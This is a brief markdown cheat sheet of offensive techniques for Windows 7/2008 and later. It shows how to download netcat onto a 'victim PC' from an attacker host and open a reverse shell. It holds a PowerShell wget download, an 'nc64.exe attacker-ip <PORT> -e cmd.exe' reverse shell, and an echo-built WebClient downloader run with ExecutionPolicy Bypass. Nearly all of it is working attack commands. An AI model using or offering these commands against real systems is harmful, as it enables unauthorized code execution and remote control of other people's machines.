## Goals
* For Win7, 2008 and above
* Support PowerShell

## Method 1
## In Victim PC
* powershell “wget http://attacker_ip/nc64.exe -OutFile nc64.exe”
* `nc64.exe attacker-ip <PORT> -e cmd.exe`

## Method 2
### In attacker PC
To create a file "wget.ps1" in victim PC
* echo $storageDir = $pwd > wget.ps1
* echo $webclient = New-Object System.Net.WebClient >>wget.ps1
* echo $url = "http://attacker_ip/nc.exe" >>wget.ps1
* echo $file = "new-exploit.exe" >>wget.ps1
* echo $webclient.DownloadFile($url,$file) >>wget.ps1

### In victim PC
To run script to download file
* powershell.exe -ExecutionPolicy Bypass -NoLogo -NonInteractive -NoProfile -File wget.ps1

### Copy and paste to non-interactive remote shell
* To copy content of the above file in a non-interactive remote shell 
* To execute and download a file